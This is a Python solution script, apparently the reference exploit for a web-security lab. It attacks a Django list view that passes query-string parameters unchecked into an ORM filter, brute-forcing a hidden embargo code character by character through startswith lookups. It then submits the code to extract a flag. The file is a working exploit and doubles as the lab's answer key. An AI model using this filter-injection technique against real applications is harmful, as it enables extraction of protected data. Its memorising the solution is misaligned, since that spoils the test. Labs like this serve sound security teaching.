#!/usr/bin/env python3
"""Reference exploit for lab 5 (Filter).

Usage: python solve.py http://127.0.0.1:<port>

The list view passes the query string straight to Release.objects.filter(), so we add
embargo_code__startswith=<prefix> and watch whether the embargoed release is still listed.
That recovers the six-letter code one character at a time; the code opens the briefing page.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request

ALPHABET = "ABCDEFGH"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def get(path):
        return opener.open(base + path, timeout=10).read().decode()

    code = ""
    while len(code) < 6:
        for ch in ALPHABET:
            query = urllib.parse.urlencode({"embargo_code__startswith": code + ch})
            if "Q4 results briefing" in get("/?" + query):
                code += ch
                break
        else:
            sys.exit(f"no continuation after {code!r}")

    page = get("/briefing/")
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    body = urllib.parse.urlencode({"csrfmiddlewaretoken": token, "code": code}).encode()
    result = opener.open(base + "/briefing/", data=body, timeout=10).read().decode()
    match = re.search(r"FLAG\{[0-9a-f]+\}", result)
    if not match:
        sys.exit("no flag on the briefing page")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
